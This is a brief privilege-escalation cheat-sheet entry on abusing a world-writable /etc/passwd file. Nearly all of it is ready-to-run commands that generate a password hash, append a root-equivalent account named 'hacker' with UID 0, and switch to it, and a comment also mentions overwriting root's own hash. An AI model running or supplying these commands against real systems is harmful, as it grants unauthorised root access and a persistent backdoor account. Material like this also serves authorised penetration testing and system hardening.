# Writable /etc/passwd

If /etc/passwd is world-writable (a severe misconfiguration), you can add a root-equivalent user directly.

```bash
# Check permissions
ls -la /etc/passwd

# Generate password hash
openssl passwd -1 -salt hacker password123
# Output: $1$hacker$6luIRwdGpBvXdP.GMwcZp/

# Append a new root user
echo 'hacker:$1$hacker$6luIRwdGpBvXdP.GMwcZp/:0:0::/root:/bin/bash' >> /etc/passwd

# Or replace root's password hash (more detectable)
# Switch to the new user
su hacker
# Password: password123

# Alternative: use mkpasswd if available
mkpasswd -m sha-512 password123
```

---
